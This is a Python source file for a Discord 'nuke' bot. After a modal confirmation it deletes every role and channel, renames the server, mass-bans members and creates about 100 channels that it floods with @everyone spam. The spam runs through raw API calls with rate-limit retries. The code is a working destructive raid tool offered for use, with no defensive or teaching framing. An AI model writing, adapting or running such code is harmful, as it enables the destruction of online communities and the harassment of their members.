import os
import asyncio
import aiohttp
import discord
from discord import app_commands
from discord.ext import commands

DEFAULT_SPAM = """|| @everyone @here || 
⢠⣤⣤⠀⠀⠀⠀⠀⢠⣤⣤⠀⠀⢠⣤⣤⣤⣤⣤⣤⣤⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⠰⣿⣿⡟⠛⠛⠛⢿⣿⣷⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⠸⣿⣿⡇⠀⠀⠀⠀⣿⣿⣧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⢘⣿⣿⡇⠀⠀⣀⣠⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⡄⠀⠀⠀⠀⣼⣿⡿⠀⠀⢨⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⢻⣿⣿⣦⣤⣤⣾⣿⣿⠃⠀⠀⠰⣿⣿⡇⠀⠀⠙⣿⣿⣦⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠉⠛⠛⠿⣟⣛⣋⠀⠀⠀⠀⠘⠛⠛⠃⠀⠀⠀⠈⠛⠛⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢀⣤⣶⣿⣿⣿⣶⣶⣤⡀⠀⠀⠀⠀⠀⣰⣶⣶⣦⠀⠀⠀⠀⠐⣶⣶⣆⠀⠀⠀⠀⢠⣶⣶⠆
⠀⠀⣴⣿⣿⠟⠉⠉⠉⠉⠻⠟⠁⠀⠀⠀⠀⣰⣿⡿⢿⣿⣆⠀⠀⠀⠀⠘⢿⣿⣦⠀⠀⣠⣿⣿⠃⠀
⠀⢸⣿⣿⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⠃⠈⣿⣿⡆⠀⠀⠀⠀⠈⢿⣿⣷⣰⣿⡿⠁⠀⠀
⠀⢸⣿⣿⡆⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⢠⣿⣿⣃⣀⣀⣸⣿⣿⡆⠀⠀⠀⠀⠀⠻⣿⣿⡟⠁⠀⠀⠀
⠀⠀⢻⣿⣿⡄⠀⠀⠀⠀⣿⣿⡇⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⠀
⠀⠀⠈⠻⢿⣿⣿⣶⣾⣿⣿⡿⠇⠀⣼⣿⡟⠀⠀⠀⠀⠀⠀⢻⣿⣷⡀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠈⠉⠉⠉⠉⠀⠀⠀⠈⠉⠉⠁⠀⠀⠀⠀⠀⠀⠈⠉⠉⠁⠀⠀⠀⠀⠉⠉⠁⠀⠀⠀⠀"""

class NukeModal(discord.ui.Modal, title="Confirm Nuke"):
    confirm = discord.ui.TextInput(label="Type YES", placeholder="YES", required=True, max_length=3)
    ban = discord.ui.TextInput(label="Ban members? (yes/no)", placeholder="yes", required=True, max_length=3)
    custom_msg = discord.ui.TextInput(
        label="Spam Message (Optional)",
        placeholder="Leave blank for default ASCII",
        required=False,
        style=discord.TextStyle.paragraph,
        max_length=2000
    )

    def __init__(self, bot):
        super().__init__()
        self.bot = bot

    async def on_submit(self, interaction: discord.Interaction):
        await interaction.response.defer(ephemeral=True)
        
        if self.confirm.value.upper() != "YES":
            return
        
        ban_enabled = self.ban.value.lower() == "yes"
        spam_text = self.custom_msg.value if self.custom_msg.value.strip() else DEFAULT_SPAM
        
        await self.bot.run_nuke(interaction, ban_enabled, spam_text)

class NukeStartView(discord.ui.View):
    def __init__(self, bot, author):
        super().__init__(timeout=60)
        self.bot = bot
        self.author = author

    async def interaction_check(self, interaction: discord.Interaction) -> bool:
        return interaction.user.id == self.author.id

    @discord.ui.button(label="Confirm", style=discord.ButtonStyle.danger)
    async def open_form(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_modal(NukeModal(self.bot))

class NukeBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.all()
        super().__init__(command_prefix="!", intents=intents)

    async def setup_hook(self):
        await self.tree.sync()

    async def on_ready(self):
        print(f"[*] Logged in as {self.user}")

    async def run_nuke(self, interaction: discord.Interaction, ban_enabled: bool, spam_text: str):
        guild = interaction.guild
        author_id = interaction.user.id
        bot_id = self.user.id
        owner_id = guild.owner_id

        counts = {"banned": 0, "channels": 0, "roles": 0, "created": 0}

        # THE THROTTLE: Only 5 operations at a time, with a tiny sleep
        async def throttled_gather(tasks, limit=5):
            for i in range(0, len(tasks), limit):
                await asyncio.gather(*tasks[i:i+limit])
                await asyncio.sleep(0.1)

        # 1. DELETE ROLES
        role_tasks = []
        for r in guild.roles:
            if not r.is_default() and not r.managed:
                async def delete_role(role=r):
                    try:
                        await role.delete(reason="Nuked")
                        counts["roles"] += 1
                    except: pass
                role_tasks.append(delete_role())
        await throttled_gather(role_tasks)

        # 2. RENAME SERVER
        try:
            await guild.edit(name="bye", reason="Nuked")
        except: pass

        # 3. DELETE CHANNELS
        channel_tasks = []
        for c in guild.channels:
            async def delete_channel(ch=c):
                try:
                    await ch.delete(reason="Nuked")
                    counts["channels"] += 1
                except: pass
            channel_tasks.append(delete_channel())
        await throttled_gather(channel_tasks)

        # 4. BAN MEMBERS
        if ban_enabled:
            ban_tasks = []
            for m in guild.members:
                if m.id not in (bot_id, author_id, owner_id) and not m.bot:
                    async def ban_member(member=m):
                        try:
                            await member.ban(reason="Nuked", delete_message_days=0)
                            counts["banned"] += 1
                        except: pass
                    ban_tasks.append(ban_member())
            await throttled_gather(ban_tasks)

        # 5. SPAM (Raw HTTP)
        async with aiohttp.ClientSession() as session:
            headers = {
                "Authorization": f"Bot {self.http.token}",
                "Content-Type": "application/json"
            }
            
            payload = {
                "content": spam_text,
                "allowed_mentions": {"parse": ["everyone", "here"]}
            }
            
            async def create_and_spam(_i):
                try:
                    async with session.post(f"https://discord.com/api/v10/guilds/{guild.id}/channels", headers=headers, json={"name": "𝐅𝐔𝐂𝐊𝐄𝐃-𝐁𝐘-𝐋𝐄𝐌𝐎𝐍", "type": 0}) as resp:
                        if resp.status == 201:
                            data = await resp.json()
                            ch_id = data["id"]
                            
                            # Wait a fraction of a second for the gateway
                            await asyncio.sleep(0.3)
                            
                            for _ in range(15):
                                async with session.post(f"https://discord.com/api/v10/channels/{ch_id}/messages", headers=headers, json=payload) as msg_resp:
                                    if msg_resp.status == 429:
                                        retry_data = await msg_resp.json()
                                        await asyncio.sleep(retry_data.get("retry_after", 1.0))
                            counts["created"] += 1
                except: pass

            # Create channels in batches of 10
            for i in range(0, 100, 10):
                await asyncio.gather(*(create_and_spam(j) for j in range(i, i + 10)))
                await asyncio.sleep(1.0) # 1 second pause to let the API breathe

        # 6. REPORT
        try:
            await interaction.followup.send(
                f"☢️ **COMPLETE**\nbanned: {counts['banned']}\ndeleted: {counts['channels']} ch · {counts['roles']} roles\ncreated: {counts['created']} channels",
                ephemeral=True
            )
        except: pass

bot = NukeBot()

@bot.tree.command(name="nuke", description="Wipe the server")
@commands.has_permissions(administrator=True)
async def nuke_cmd(interaction: discord.Interaction):
    await interaction.response.defer(ephemeral=True)
    
    embed = discord.Embed(
        title="☢️ Confirm", 
        description="Wipe this server?",
        color=discord.Color.dark_gray()
    )
    view = NukeStartView(bot, interaction.user)
    
    await interaction.followup.send(embed=embed, view=view, ephemeral=True)

if __name__ == "__main__":
    bot.run(os.environ["DISCORD_TOKEN"])
